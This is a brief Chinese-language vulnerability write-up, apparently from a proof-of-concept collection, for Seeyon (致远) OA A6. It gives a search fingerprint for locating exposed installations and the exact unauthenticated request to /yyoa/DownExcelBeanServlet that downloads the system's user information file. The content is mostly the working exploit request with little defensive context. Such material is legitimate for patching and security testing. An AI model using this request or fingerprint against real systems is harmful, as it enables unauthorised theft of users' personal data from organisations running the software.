## 漏洞描述

致远OA A6 存在某个未授权的接口导致任意访问者可下载OA中的用户信息

```
title="致远A8+协同管理软件.A6
```

## 复现

访问如下URL即可跳转下载用户信息文件

```
/yyoa/DownExcelBeanServlet?contenttype=username&contentvalue=&state=1&per_id=0
```

![](images/CleanShot2024-09-21at19.59.38@2x.png)
